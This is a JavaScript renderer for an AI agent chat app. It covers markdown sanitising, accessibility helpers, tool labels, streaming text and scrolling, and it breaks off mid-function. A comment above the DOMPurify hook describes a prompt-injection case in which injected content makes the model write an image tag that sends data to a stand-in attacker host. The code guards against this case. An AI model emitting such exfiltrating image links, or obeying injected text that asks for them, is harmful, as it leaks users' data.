/* DROPs renderer — core state, chat rendering and live agent events. */
'use strict';
const api = window.drops;
const $ = (s, el = document) => el.querySelector(s);
const $$ = (s, el = document) => [...el.querySelectorAll(s)];
const h = (tag, cls, text) => { const e = document.createElement(tag); if (cls) e.className = cls; if (text != null) e.textContent = text; return e; };
// Makes a row built from a <div> reachable and operable by keyboard: it behaves like a button, so
// Enter and Space activate it and screen readers announce it. Used for the session list and file tree.
const clickable = (el, label) => {
  el.setAttribute('role', 'button');
  if (!el.hasAttribute('tabindex')) el.tabIndex = 0;
  if (label && !el.getAttribute('aria-label')) el.setAttribute('aria-label', label);
  el.addEventListener('keydown', (e) => {
    if (e.target !== el) return;
    if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); el.click(); }
  });
  return el;
};
// Keeps Tab inside an open dialog (role="dialog" aria-modal="true") and remembers where focus was, so it
// can be put back when the dialog closes. Returns a restore function.
const trapFocus = (root, restore) => {
  const prev = restore || document.activeElement;
  const sel = 'a[href],button:not([disabled]),input:not([disabled]),select:not([disabled]),textarea:not([disabled]),[tabindex]:not([tabindex="-1"])';
  const onKey = (e) => {
    if (e.key !== 'Tab') return;
    const items = [...root.querySelectorAll(sel)].filter((el) => el.offsetParent !== null || el === document.activeElement);
    if (!items.length) return;
    const first = items[0], last = items[items.length - 1];
    if (e.shiftKey && document.activeElement === first) { e.preventDefault(); last.focus(); }
    else if (!e.shiftKey && document.activeElement === last) { e.preventDefault(); first.focus(); }
  };
  root.addEventListener('keydown', onKey, true);
  const first = root.querySelector(sel);
  if (first && !root.contains(document.activeElement)) first.focus();
  return () => {
    root.removeEventListener('keydown', onKey, true);
    if (prev && prev.focus) { try { prev.focus(); } catch { /* detached */ } }
  };
};
// Associates each control in a dialog with its visible caption when it has no accessible name yet.
const labelControls = (root) => {
  for (const item of root.querySelectorAll('.set-item')) {
    const label = item.querySelector('.set-label');
    const ctrl = item.querySelector('input, select, textarea, button');
    if (!label || !ctrl || ctrl.getAttribute('aria-label') || ctrl.getAttribute('aria-labelledby')) continue;
    const text = (label.textContent || '').replace(/\s+/g, ' ').trim();
    if (text) ctrl.setAttribute('aria-label', text);
  }
  return root;
};
const esc = (s) => String(s ?? '').replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
const fmtTok = (n) => (n >= 1e6 ? (n / 1e6).toFixed(2) + 'M' : n >= 1e3 ? (n / 1e3).toFixed(1) + 'k' : String(n || 0));
const fmtCost = (c) => '$' + (c || 0).toFixed(c && c < 1 ? 3 : 2);
const baseName = (p) => (p || '').split(/[\\/]/).filter(Boolean).pop() || p;
const timeAgo = (t) => { const s = (Date.now() - t) / 1000; return s < 60 ? 'just now' : s < 3600 ? `${Math.floor(s / 60)}m ago` : s < 86400 ? `${Math.floor(s / 3600)}h ago` : `${Math.floor(s / 86400)}d ago`; };

const S = { info: null, settings: null, theme: 'dark', lens: 'default', project: null, sessions: [], current: null, views: new Map(), git: null, attachments: [] };
const INTERRUPTED = '[Request interrupted by user]';
const STOPPED_BY_ERROR = '[DROPs] Stopped by an error:';
const DROPS_NOTES = { plan: 'DROPs gave the agent the requirement checklist', 'evidence check': 'Evidence check: some requirements still need proof', 'completion guard': 'Completion guard: the task list still has open items', 'completion audit': 'Completion audit: a reviewer found missing work' };
const SUMMARY_PREFIX = '[Context summary of the earlier conversation';
const CONTEXT_MAX = 1_000_000; // fallback when a model's own window is unknown
/** The context window of the chosen model (each model has its own; 'auto' and unknown models fall back). */
function contextMax() { const id = $('#modelSel')?.value; return S.info?.models.find((x) => x.id === id)?.context || CONTEXT_MAX; }

// ---------- markdown ----------
marked.use({ gfm: true, breaks: false });
const PROJECT_IMAGE = /\.(?:png|jpe?g|gif|webp)$/i;
const IMAGE_DATA = /^data:image\/(?:png|jpe?g|gif|webp);base64,/i;
const PROJECT_DOCUMENT = /(?:\.(?:js|jsx|ts|tsx|mjs|cjs|py|json|md|mdx|html|htm|css|scss|less|yml|yaml|toml|sh|bash|ps1|sql|go|rs|java|cs|c|cpp|h|hpp|rb|php|vue|svelte|env|txt|xml|lock|svg|pdf|adoc|rst|csv)|(?:^|\/)(?:dockerfile|makefile|readme|license|changelog|notice|authors))$/i;
function markdownFileReference(value) {
  let path = String(value || '').trim();
  if (/^file:\/\/\//i.test(path)) path = path.slice('file://'.length).replace(/^\/(?=[a-z]:[\\/])/i, '');
  else if (/^(?:[a-z][a-z\d+.-]*:|[\\/]{2})/i.test(path) && !/^[a-z]:[\\/]/i.test(path)) return null;
  const lineAnchor = path.match(/#L(\d+)(?:-L\d+)?$/i);
  const withoutAnchor = path.split('#', 1)[0];
  if (withoutAnchor.includes('?')) return null;
  try { path = decodeURIComponent(withoutAnchor).replace(/\\/g, '/'); } catch { return null; }
  const match = path.match(/^(.*?)(?::(\d+))?$/);
  if (!match || /[\x00-\x1f]/.test(match[1]) || (!PROJECT_DOCUMENT.test(match[1]) && !PROJECT_IMAGE.test(match[1]))) return null;
  return { file: match[1], line: Number(lineAnchor?.[1] || match[2] || 0) || 0 };
}

function projectImagePath(value) {
  let file = String(value || '').trim();
  if (/^file:\/\/\//i.test(file)) {
    file = file.slice('file://'.length).replace(/^\/(?=[a-z]:\/)/i, '');
  } else if (/^(?:[a-z][a-z\d+.-]*:|[\\/]{2})/i.test(file) && !/^[a-z]:[\\/]/i.test(file)) {
    return '';
  }
  try { file = decodeURIComponent(file); } catch { return ''; }
  return PROJECT_IMAGE.test(file) ? file.replace(/\\/g, '/') : '';
}
// A picture in an answer must never load by itself: a prompt injection (a web page or file the agent read)
// could make the model write ![](https://attacker/?data=…) and the window would send that data out on
// load. Only raster data and images read through the project's local file API can show inline.
DOMPurify.addHook('uponSanitizeElement', (node, data) => {
  if (data.tagName === 'a') {
    const file = projectImagePath(node.getAttribute('href'));
    if (file) node.setAttribute('data-project-image', file);
    else {
      const ref = markdownFileReference(node.getAttribute('href'));
      if (ref) {
        node.setAttribute('data-project-file', ref.file);
        node.setAttribute('data-project-line', String(ref.line));
      }
    }
    return;
  }
  if (data.tagName !== 'img') return;
  const src = node.getAttribute('src') || '';
  if (IMAGE_DATA.test(src)) return;
  const a = document.createElement('a');
  const file = projectImagePath(src);
  const caption = node.getAttribute('alt') || (file ? baseName(file) : src.replace(/^https?:\/\//i, '').slice(0, 60));
  a.textContent = file ? caption : `[image: ${caption}]`;
  if (/^https?:\/\//i.test(src)) {
    a.setAttribute('href', src);
    a.setAttribute('rel', 'noopener noreferrer');
  } else if (file) {
    a.setAttribute('data-project-image', file);
    a.setAttribute('data-image-embed', 'true');
  }
  node.replaceWith(a);
});

function imagePhase(label) {
  if (/^(?:before\b|আগে)/i.test(label || '')) return 'before';
  if (/^(?:after\b|পরে)/i.test(label || '')) return 'after';
  return '';
}

function screenshotKey(label) {
  return label.replace(/^(?:before\b|after\b|আগে|পরে)\s*[:–—-]?\s*/i, '').trim().toLowerCase();
}

function screenshotGallery(entries, { comparison = false, missingBaseline = false } = {}) {
  const gallery = h('div', 'chat-screenshot-gallery');
  if (comparison) gallery.classList.add('is-comparison');
  if (missingBaseline) gallery.appendChild(h('div', 'chat-screenshot-note', 'No matching Before screenshot available.'));
  for (const entry of entries) {
    const card = h('figure', 'chat-screenshot-card');
    const open = h('button', 'chat-screenshot-open');
    open.type = 'button';
    open.setAttribute('aria-label', `View ${entry.caption}`);
    open.disabled = true;
    const img = h('img');
    img.alt = entry.caption;
    img.hidden = true;
    const status = h('span', 'chat-screenshot-status', 'Loading image…');
    img.onload = () => { img.hidden = false; status.hidden = true; open.disabled = false; };
    img.onerror = () => { status.textContent = 'Image could not be displayed.'; };
    open.onclick = (event) => { event.stopPropagation(); openImageLightbox(img, open); };
    open.append(img, status);
    card.append(open, h('figcaption', '', entry.caption));
    gallery.appendChild(card);
    if (entry.src) img.src = entry.src;
    else entry.load().then(({ src, error }) => {
      if (src) img.src = src;
      else status.textContent = error || 'Image could not be displayed.';
    });
  }
  return gallery;
}

function rememberScreenshot(v, label, source, comparisonId) {
  const src = `data:${source?.media_type};base64,${source?.data || ''}`;
  if (label && source?.data && IMAGE_DATA.test(src)) (v.turnScreenshots ||= []).push({ caption: label, src, comparisonId });
}

function screenshotGalleries(shots) {
  const galleries = document.createDocumentFragment();
  const screens = new Map();
  const unpaired = [];
  for (const shot of shots) {
    const phase = imagePhase(shot.caption);
    if (!phase) { unpaired.push(shot); continue; }
    const key = shot.comparisonId || screenshotKey(shot.caption);
    const pair = screens.get(key) || {};
    if (phase === 'after' || !pair.before) pair[phase] = shot;
    screens.set(key, pair);
  }
  let missingBaseline = false;
  for (const [key, pair] of screens) {
    if (pair.before || !pair.after) continue;
    const candidates = [...screens].filter(([candidate, before]) => before.before && !before.after && key.startsWith(candidate + ' '));
    if (candidates.length === 1) {
      candidates[0][1].after = pair.after;
      screens.delete(key);
    }
  }
  for (const { before, after } of screens.values()) {
    if (before && after) galleries.appendChild(screenshotGallery([before, after], { comparison: true }));
    else {
      if (after) missingBaseline = true;
      unpaired.push(before || after);
    }
  }
  if (unpaired.length) galleries.appendChild(screenshotGallery(unpaired, { missingBaseline }));
  return galleries;
}

function appendTurnScreenshots(v) {
  const shots = v.turnScreenshots || [];
  v.turnScreenshots = [];
  if (shots.length) place(v, screenshotGalleries(shots));
}

async function loadProjectImage(root, file) {
  try { return await api.readProjectImage(root, projectRelativeReference(root, file)); }
  catch { return { error: 'Could not read this project image.' }; }
}

function projectRelativeReference(root, file) {
  const scope = String(root || '').replace(/\\/g, '/').replace(/\/+$/, '');
  const normalized = file.replace(/\\/g, '/');
  const key = (value) => /^[a-z]:\//i.test(value) ? value.toLowerCase() : value;
  return scope && key(normalized).startsWith(key(scope + '/')) ? normalized.slice(scope.length + 1) : normalized;
}

async function openProjectImage(root, file, caption, trigger) {
  const { src, error } = await loadProjectImage(root, file);
  if (!src) { toast(error || 'Image could not be displayed.'); return; }
  const img = h('img');
  img.src = src;
  img.alt = caption || baseName(file);
  openImageLightbox(img, trigger);
}

function groupMarkdownImages(el, root) {
  let run = [];
  const flush = () => {
    if (!run.length) return;
    const entries = run.flatMap((p) => Array.from(p.children, (node) => {
      const file = node.dataset.projectImage;
      return file ? { caption: node.textContent.trim() || baseName(file), load: () => loadProjectImage(root, file) }
        : { caption: node.alt || 'Screenshot', src: node.getAttribute('src') };
    }));
    run[0].replaceWith(screenshotGalleries(entries));
    for (const p of run.slice(1)) p.remove();
    run = [];
  };
  for (const node of [...el.children]) {
    if (node.matches('p') && node.children.length && [...node.childNodes].every((child) =>
      child.nodeType === Node.TEXT_NODE ? !child.textContent.trim() : child.matches?.('a[data-project-image][data-image-embed], img[src^="data:image/"]'))) run.push(node);
    else flush();
  }
  flush();
}

const renderedMarkdown = new WeakMap();
function bindMarkdownFile(el, project, file, line, image = false) {
  file = projectRelativeReference(project, file);
  line = Number.isSafeInteger(line) && line > 0 ? line : 0;
  const ext = file.match(/\.([a-z0-9]+)$/i)?.[1]?.toUpperCase().slice(0, 4) || 'FILE';
  const label = image ? `View ${file}` : `Open ${file}${line ? `:${line}` : ''} in editor`;
  el.classList.add('md-file-ref');
  el.dataset.ext = ext === 'JSON' ? '{}' : ext;
  el.title = label;
  const activate = (event) => {
    event.preventDefault();
    if (image) openProjectImage(project, file, baseName(file), el);
    else if (project !== S.project) toast('Open this project to view its file.');
    else if (/\.pdf$/i.test(file)) api.openPath(project, file).then((error) => { if (error) toast(error); }).catch((error) => toast(error.message));
    else Editor.openFile(file, line);
  };
  el.onclick = activate;
  if (el.tagName === 'A') el.href = '#';
  else {
    el.tabIndex = 0;
    el.setAttribute('role', 'link');
    el.setAttribute('aria-label', file + (line ? `:${line}` : ''));
    el.onkeydown = (event) => { if (event.key === 'Enter' || event.key === ' ') activate(event); };
  }
}

function reconcileMarkdown(el, parsed, start = null) {
  const old = [];
  for (let node = start; node; node = node.nextSibling) old.push(node);
  const next = [...parsed.childNodes];
  for (let i = 0; i < next.length; i++) {
    if (old[i]?.classList?.contains('md-table-wrap') && next[i].nodeName === 'TABLE') {
      const shown = old[i].querySelector(':scope > table');
      if (shown && !shown.isEqualNode(next[i])) shown.replaceWith(next[i]);
      continue;
    }
    if (!old[i]) el.appendChild(next[i]);
    else if (!old[i].isEqualNode(next[i])) {
      const before = old[i].firstChild;
      const after = next[i].firstChild;
      if (old[i].nodeName === next[i].nodeName && /^(P|H[1-6]|LI|BLOCKQUOTE)$/.test(old[i].nodeName) &&
          before?.nodeType === Node.TEXT_NODE && after?.nodeType === Node.TEXT_NODE &&
          !before.nextSibling && !after.nextSibling && after.data.startsWith(before.data)) {
        before.appendData(after.data.slice(before.length));
      } else if (old[i].nodeName === 'PRE' && next[i].nodeName === 'PRE') {
        const oldCode = old[i].querySelector('code');
        const nextCode = next[i].querySelector('code');
        if (oldCode && nextCode) {
          if (oldCode.textContent === nextCode.textContent) continue;
          if (nextCode.textContent.startsWith(oldCode.textContent)) {
            oldCode.textContent = nextCode.textContent;
            continue;
          }
        }
        old[i].replaceWith(next[i]);
      } else old[i].replaceWith(next[i]);
    }
  }
  for (const node of old.slice(next.length)) node.remove();
}

function ensureCodeHeads(el, final = false) {
  el.querySelectorAll('pre > code').forEach((c) => {
    const pre = c.parentElement;
    if (!pre) return;
    const lang = (c.className.match(/language-(\S+)/) || [])[1] || '';
    if (!pre.querySelector(':scope > .code-head')) {
      const head = h('div', 'code-head');
      pre.tabIndex = 0;
      pre.setAttribute('aria-label', lang ? `${lang} code block` : 'Code block');
      head.append(h('span', '', lang || 'code'));
      pre.prepend(head);
    }
    if (!final) return;
    if (!c.dataset.highlighted) {
      try { if (lang && hljs.getLanguage(lang)) hljs.highlightElement(c); else hljs.highlightElement(c); } catch { /* ignore */ }
      c.dataset.highlighted = '1';
    }
    const head = pre.querySelector(':scope > .code-head');
    if (!head || head.dataset.bound === '1') return;
    head.dataset.bound = '1';
    if (/^(html|svg)$/i.test(lang)) {
      const pv = h('button', 'btn ghost sm', 'Preview');
      pv.onclick = () => {
        const bg = h('div', 'modal-bg');
        const mod = h('div', 'modal'); mod.style.width = 'min(820px, 92vw)';
        mod.setAttribute('role', 'dialog'); mod.setAttribute('aria-modal', 'true'); mod.setAttribute('aria-label', 'Artifact preview');
        const mh = h('div', 'modal-head'); mh.innerHTML = `<span>${esc(lang.toUpperCase())} Artifact Preview</span>`;
        const cl = h('button', 'icon-btn'); cl.innerHTML = icon('x'); cl.setAttribute('aria-label', 'Close artifact preview');
        mh.appendChild(cl);
        const fr = h('iframe');
        fr.setAttribute('sandbox', '');
        fr.title = 'Static artifact preview'; fr.tabIndex = -1;
        fr.style.cssText = 'width:100%;height:420px;border:0;background:#fff;border-radius:0 0 12px 12px';
        fr.srcdoc = /^svg$/i.test(lang) ? `<!doctype html><html><body style="margin:0;display:grid;place-items:center;min-height:100vh">${c.textContent}</body></html>` : c.textContent;
        mod.append(mh, fr); bg.appendChild(mod); document.body.appendChild(bg);
        const release = trapFocus(mod, pv);
        const close = () => { document.removeEventListener('keydown', escape, true); bg.remove(); release(); };
        const escape = (e) => { if (e.key === 'Escape') { e.stopPropagation(); close(); } };
        document.addEventListener('keydown', escape, true);
        cl.onclick = close;
        bg.onclick = (e) => { if (e.target === bg) close(); };
      };
      head.append(pv);
    }
    const b = h('button', 'btn ghost sm'); b.innerHTML = icon('copy', 'xs') + 'Copy';
    b.onclick = async () => {
      try { await navigator.clipboard.writeText(c.textContent); }
      catch { toast('Could not copy this code block.'); return; }
      b.innerHTML = icon('check', 'xs') + 'Copied';
      setTimeout(() => (b.innerHTML = icon('copy', 'xs') + 'Copy'), 1200);
    };
    head.append(b);
  });
}

// Tables scroll inside a wrapper. It is added while the reply streams too, so the table does not change
// size when the answer finishes.
function wrapMarkdownTables(el, final) {
  el.querySelectorAll('table').forEach((tbl) => {
    let wrap = tbl.parentElement?.classList.contains('md-table-wrap') ? tbl.parentElement : null;
    if (!wrap) {
      wrap = h('div', 'md-table-wrap');
      tbl.replaceWith(wrap);
      wrap.appendChild(tbl);
    }
    if (final && !wrap.hasAttribute('role')) {
      wrap.tabIndex = 0;
      wrap.setAttribute('role', 'region');
      wrap.setAttribute('aria-label', 'Scrollable table');
      for (const header of tbl.querySelectorAll('thead th')) header.scope = 'col';
    }
  });
}

function renderMd(el, text, final, project = S.project, skipReconcile = false) {
  if (!skipReconcile) {
    const parsed = DOMPurify.sanitize(marked.parse(text || ''), { RETURN_DOM_FRAGMENT: true });
    reconcileMarkdown(el, parsed, el.firstChild);
  }
  ensureCodeHeads(el, final);
  if (!final) return;
  renderedMarkdown.set(el, text || '');
  if (final) groupMarkdownImages(el, project);
  el.querySelectorAll('a').forEach((a) => {
    const imageFile = a.dataset.projectImage;
    if (imageFile) {
      a.href = '#';
      a.title = `View ${imageFile}`;
      a.onclick = (event) => {
        event.preventDefault();
        openProjectImage(project, imageFile, a.textContent.trim(), a);
      };
      return;
    }
    if (project && a.dataset.projectFile) {
      bindMarkdownFile(a, project, a.dataset.projectFile, Number(a.dataset.projectLine || 0));
      return;
    }
    a.setAttribute('target', '_blank');
    a.setAttribute('rel', 'noopener noreferrer');
  });
  wrapMarkdownTables(el, true);
  // file:line references open in the editor (only for real file paths/extensions, not console.log or e.g.)
  el.querySelectorAll('code').forEach((c) => {
    if (!project || c.closest('pre, a')) return;
    const ref = markdownFileReference(c.textContent);
    if (ref) bindMarkdownFile(c, project, ref.file, ref.line, PROJECT_IMAGE.test(ref.file));
  });
}

// ---------- tools metadata ----------
const TOOL_INFO = {
  read_file: ['Read', 'fileCode'], browser: ['Browser', 'globe'], write_file: ['Write', 'filePlus'], edit_file: ['Edit', 'pencil'], multi_edit: ['Edit', 'pencil'],
  list_dir: ['List', 'folder'], glob: ['Find', 'search'], grep: ['Search', 'textSearch'], powershell: ['Run', 'terminal'], shell: ['Run', 'terminal'],
  todo_write: ['Plan', 'list'], check_requirement: ['Verify', 'shield'], web_search: ['Web search', 'globe'], web_fetch: ['Fetch', 'globe'], fetch_url: ['Fetch', 'globe'],
  start_process: ['Start process', 'play'], process_output: ['Process output', 'terminal'], stop_process: ['Stop process', 'square'],
  task: ['Sub-agent', 'bot'], app: ['App', 'monitor'], computer: ['Computer', 'monitor'], skill: ['Skill', 'bookmark'], schedule: ['Schedule', 'clock'], impact: ['Impact', 'branch'], find_breaking_change: ['Find the breaking change', 'search'], audit: ['Audit', 'shield'], remember: ['Remember', 'bookmark'], ask_user: ['Question', 'info'],
};
const isShellTool = (n) => n === 'shell' || n === 'powershell';
const toolInfo = (name) => TOOL_INFO[name] || (name.startsWith('mcp__') ? ['MCP', 'plug'] : [name, 'file']);
function summarize(name, input = {}) {
  if (isShellTool(name)) return input.description || input.command;
  if (name.startsWith('mcp__')) return name.split('__').slice(1).join(' · ');
  if (name === 'grep') return `/${input.pattern}/${input.glob ? ' in ' + input.glob : ''}`;
  if (name === 'glob') return input.pattern;
  if (name === 'web_search') return input.query;
  if (name === 'ask_user') return input.question;
  if (name === 'web_fetch' || name === 'fetch_url') return input.url;
  if (name === 'start_process') return input.name || input.command;
  if (name === 'process_output' || name === 'stop_process') return input.id;
  if (name === 'task') return input.description;
  if (name === 'remember') return input.note;
  if (name === 'browser') return [input.action, input.url || input.target || input.key || ''].filter(Boolean).join(' ');
  if (name === 'app') return [input.action, input.target || input.url || ''].filter(Boolean).join(' ');
  return input.path || '';
}

// ---------- views ----------
function makeView(data) {
  const el = h('div', 'thread');
  el.hidden = true;
  $('#threads').appendChild(el);
  const lastM = data.messages?.[data.messages.length - 1];
  const lastTxt = lastM && lastM.role === 'assistant' && Array.isArray(lastM.content)
    ? lastM.content.map((b) => b.text || '').join(' ')
    : '';
  const v = { id: data.id, data, el, busy: !!data.busy, blocks: new Map(), tools: new Map(), waiting: new Set(), pendingPrompts: [], working: null, lastWeb: null, turnStartCost: 0, procs: new Map(), lastAborted: lastTxt.includes(INTERRUPTED), lastError: lastTxt.includes(STOPPED_BY_ERROR), scroll: { top: 0, bottom: 0, following: true } };
  restoreToolActivity(v);
  v.proof = data.busy ? [] : (data.turns?.at(-1)?.proof || []);
  v.activeInlineIds = new Set(data.activeInlineIds || []);
  for (const p of data.procs || []) v.procs.set(p.id, { ...p, out: '' });
  S.views.set(data.id, v);
  renderHistory(v);
  if (v.busy) setWorking(v, true);
  return v;
}
const currentView = () => S.views.get(S.current);

function makeAssistantGroup(v, working = false) {
  const row = h('div', 'agent-turn-row');
  const orbWrap = h('div', 'agent-turn-orb');
  if (window.DROPsUI?.DropletOrb) {
    v.latestOrb?.setState?.('idle');
    v.latestOrb = window.DROPsUI.DropletOrb({ size: 'mini', state: working ? 'working' : 'idle' });
    orbWrap.appendChild(v.latestOrb);
  }
  const body = h('div', 'assistant agent-turn-body');
  row.append(orbWrap, body);
  place(v, row);
  return body;
}
function friendlyErrorSummary(raw) {
  const s = String(raw || '').trim();
  const code = s.match(/\b(5\d{2}|429|401|403|404)\b/)?.[1];
  if (code === '429') return 'The model service is busy right now (429). Please try again shortly.';
  if (code === '401' || code === '403') return `Authentication failed (${code}). Check your API key in Settings.`;
  if (code && code.startsWith('5')) return `The model service had a problem (${code}). Retried automatically.`;
  if (/timeout|timed out|ETIMEDOUT|ECONNRESET|ECONNREFUSED|network/i.test(s)) return 'The connection timed out. Please try again.';
  return 'Something went wrong while running this step.';
}
function emptyResponseEl(v, prompt) {
  const box = h('div', 'empty-resp');
  box.append(h('span', 'empty-resp-txt', 'No response from the model.'));
  const retry = h('button', 'ui-text-btn empty-resp-retry', 'Retry');
  retry.type = 'button';
  retry.onclick = () => resendPrompt(v, prompt);
  if (prompt) box.appendChild(retry);
  return box;
}
function place(v, el) {
  if (v.historyTarget) return v.historyTarget.appendChild(el);
  if (v.holdTail && el.classList) el.classList.add('turn-tail-pending');
  if (el.classList?.contains('msg-user') || el.classList?.contains('inline-reply')) {
    v.group = null;
    v.progressHost = null;
  }
  if (v.working && v.working.parentElement === v.el) v.el.insertBefore(el, v.working);
  else v.el.appendChild(el);
  autoScroll(v);
  return el;
}
let chatScrollView, chatScrollFrame = 0, chatScrollAt = 0;
const reducedChatMotion = matchMedia('(prefers-reduced-motion: reduce)');
const responsePaints = new WeakMap();
const responseGraphemes = new Intl.Segmenter(undefined, { granularity: 'grapheme' });
// A long, single plain paragraph only needs one Text node while it streams.
// Keep the normal sanitized Markdown renderer for formatting and final output.
const plainResponse = /^[\p{L}\p{M}\p{N} .,!?…'’“”()–—]+$/u;

// Keep completed top-level blocks mounted while the trailing Markdown continues to change.
// References and raw HTML use the full tail, and the final draw always parses the whole response.
const stableMarkdownBlocks = new Set(['space', 'paragraph', 'heading', 'code', 'hr', 'table', 'list', 'blockquote']);
function renderDraftMarkdown(el, paint) {
  const tail = paint.text.slice(paint.markdownOffset, paint.shown);
  const tokens = marked.lexer(tail, { gfm: true, breaks: false });
  let consumed = 0;
  let freeze = 0;
  let frozenChars = 0;
  // An unfinished block can still join the block immediately before it.
  let unsettled = tokens.length;
  for (let remaining = 2; unsettled > 0 && remaining > 0;) {
    if (tokens[--unsettled].type !== 'space') remaining--;
  }
  for (let i = 0; i < unsettled; i++) {
    const token = tokens[i];
    if (!stableMarkdownBlocks.has(token.type) || (token.type !== 'code' && /[\[<]/.test(token.raw))
      || !tail.startsWith(token.raw, consumed)) break;
    consumed += token.raw.length;
    if (token.type === 'space') {
      freeze = i + 1;
      frozenChars = consumed;
    }
  }
  const fragment = (blocks) => DOMPurify.sanitize(marked.parser(blocks, { gfm: true, breaks: false }), { RETURN_DOM_FRAGMENT: true });
  if (!freeze) {
    reconcileMarkdown(el, fragment(tokens), paint.markdownAnchor ? paint.markdownAnchor.nextSibling : el.firstChild);
    ensureCodeHeads(el, false);
    wrapMarkdownTables(el, false);
    return;
  }
  const frozen = fragment(tokens.slice(0, freeze));
  const remainder = fragment(tokens.slice(freeze));
  const firstTail = paint.markdownAnchor ? paint.markdownAnchor.nextSibling : el.firstChild;
  const count = frozen.childNodes.length;
  frozen.appendChild(remainder);
  reconcileMarkdown(el, frozen, firstTail);
  ensureCodeHeads(el, false);
  wrapMarkdownTables(el, false);
  paint.markdownOffset += frozenChars;
  for (let i = 0; i < count; i++) {
    paint.markdownAnchor = paint.markdownAnchor ? paint.markdownAnchor.nextSibling : el.firstChild;
  }
}

function snapWordEnd(text, start, end) {
  if (end >= text.length) return text.length;
  // Advance to the next horizontal space/punctuation boundary (stop at newlines) within 14 chars.
  const slice = text.slice(end, Math.min(text.length, end + 14));
  const m = slice.match(/^[^\s.,!?;:)\]]*(?:[^\S\n]+|[.,!?;:)\]]+[^\S\n]*)?/);
  if (m && m[0] && end + m[0].length > start) return end + m[0].length;
  const grapheme = end > start ? responseGraphemes.segment(text.slice(start)).containing(end - start - 1) : null;
  return grapheme ? start + grapheme.index + grapheme.segment.length : end;
}

// Providers sometimes deliver an entire reply in one chunk. Pace the visible text
// without delaying tools, saving the answer, or the next turn.
function paintResponse(v, el, text, final = false) {
  const twApi = typeof window !== 'undefined' ? /** @type {any} */ (window).DROPsTypewriter : null;
  if (!twApi?.TypewriterMessage) {
    renderMd(el, text, final, v.data.projectDir);
    if (final) el.classList.remove('is-streaming');
    autoScroll(v);
    return;
  }
  let tw = responsePaints.get(el);
  if (!tw) {
    tw = new twApi.TypewriterMessage({
      el,
      renderSanitized: (target, mdText) => renderMd(target, mdText, false, v.data.projectDir),
      renderIncremental: (target, _safeText, streamState) => renderDraftMarkdown(target, streamState),
      isReducedMotion: () => reducedChatMotion.matches || v.el.hidden || document.hidden,
      onProgress: () => autoScroll(v),
      onComplete: (fullText) => {
        renderMd(tw.bodyEl || el, fullText, true, v.data.projectDir, true);
        el.classList.remove('is-streaming');
        responsePaints.delete(el);
        revealTurnTail(v);
        if (v.id === S.current) renderMissionBar(v);
        autoScroll(v);
      },
    });
    responsePaints.set(el, tw);
  }
  tw.pushText(text, final);
}

// The footer, result chips and next-step card of a turn wait until its answer has finished typing, so
// the still-growing answer never pushes them down. They are added last, so showing them moves nothing.
function revealTurnTail(v) {
  if (v.el.querySelector('.md.is-streaming:not(.inline-reply .md)')) return;
  clearTimeout(v.tailTimer);
  for (const el of v.el.querySelectorAll('.turn-tail-pending')) el.classList.remove('turn-tail-pending');
}

const chatBottom = (wrap) => Math.max(0, wrap.scrollHeight - wrap.clientHeight);

// The bars above the composer float over the thread; the thread keeps the same space free at its end so
// the last message is never hidden under them, and a followed chat stays pinned when they appear.
(() => {
  const overlays = document.getElementById('composerOverlays');
  if (!overlays || typeof ResizeObserver !== 'function') return;
  let last = -1;
  new ResizeObserver(() => {
    const height = Math.ceil(overlays.offsetHeight);
    if (height === last) return;
    last = height;
    document.documentElement.style.setProperty('--composer-overlay-h', `${height}px`);
    const v = typeof currentView === 'function' ? currentView() : null;
    if (v?.scroll?.following) autoScroll(v);
  }).observe(overlays);
})();

function setChatFollow(v, following) {
  v.scroll.following = following;
  $('#threadWrap').classList.toggle('following-chat', following);
  if (!following && chatScrollFrame) {
    cancelAnimationFrame(chatScrollFrame);
    chatScrollFrame = 0;
  }
}

function setChatScrollTop(v, wrap, top, bottom = chatBottom(wrap)) {
  wrap.scrollTop = top;
  v.scroll.top = wrap.scrollTop;
  v.scroll.bottom = bottom;
}

function syncChatScroll(v) {
  if (chatScrollView === v) { if (v) autoScroll(v); return; }
  if (chatScrollFrame) cancelAnimationFrame(chatScrollFrame);
  chatScrollFrame = 0;
  chatScrollView = v;
  if (!v) return;
  const wrap = $('#threadWrap');
  setChatFollow(v, v.scroll.following);
  if (wrap.clientHeight) setChatScrollTop(v, wrap, v.scroll.following ? wrap.scrollHeight : v.scroll.top);
  autoScroll(v);
}

function autoScroll(v, force = false) {
  if (v !== chatScrollView || S.current !== v.id) return;
  const wrap = $('#threadWrap');
  if (force) setChatFollow(v, true);
  if (!v.scroll.following) return;
  const bottom = chatBottom(wrap);
  const immediateRemaining = bottom - wrap.scrollTop;
  if (!force && !chatScrollFrame && wrap.clientHeight && (reducedChatMotion.matches || immediateRemaining <= 56)) {
    setChatScrollTop(v, wrap, wrap.scrollHeight, bottom);
    return;
  }
  if (chatScrollFrame) return;

  // Keep one animation targeting the latest measured bottom as text, cards and images arrive.
  chatScrollAt = performance.now();
  const advance = (now) => {
    chatScrollFrame = 0;
    if (v !== chatScrollView || !wrap.clientHeight) return;
    updateFloatIsland();
    if (!v.scroll.following) return;
    const bottom = chatBottom(wrap);
    const remaining = bottom - wrap.scrollTop;
    if (reducedChatMotion.matches || remaining <= 2) {
      // scrollHeight and clientHeight round separately at fractional zoom. Let the browser clamp.
      setChatScrollTop(v, wrap, wrap.scrollHeight, bottom);
      return;
    }
    const elapsed = Math.max(1, Math.min(50, now - chatScrollAt));
    chatScrollAt = now;
    const step = Math.max(2, remaining * (1 - Math.exp(-elapsed / 42)));
    setChatScrollTop(v, wrap, Math.min(bottom, wrap.scrollTop + step), bottom);
    if (bottom - wrap.scrollTop > 2) chatScrollFrame = requestAnimationFrame(advance);
    else setChatScrollTop(v, wrap, wrap.scrollHeight, bottom);
  };
  chatScrollFrame = requestAnimationFrame(advance);
}

function initChatScroll() {
  const wrap = $('#threadWrap');
  const pause = () => {
    const v = chatScrollView;
    if (v) setChatFollow(v, false);
  };
  wrap.addEventListener('scroll', () => {
    const v = chatScrollView;
    if (v && wrap.clientHeight) {
      const top = wrap.scrollTop;
      const bottom = chatBottom(wrap);
      const resized = bottom !== v.scroll.bottom;
      v.scroll.bottom = bottom;
      if (Math.abs(top - v.scroll.top) > 0.5) {
        const towardBottom = top > v.scroll.top;
        v.scroll.top = top;
        const distance = bottom - top;
        // Removing the working row or changing the viewport can clamp the browser's offset.
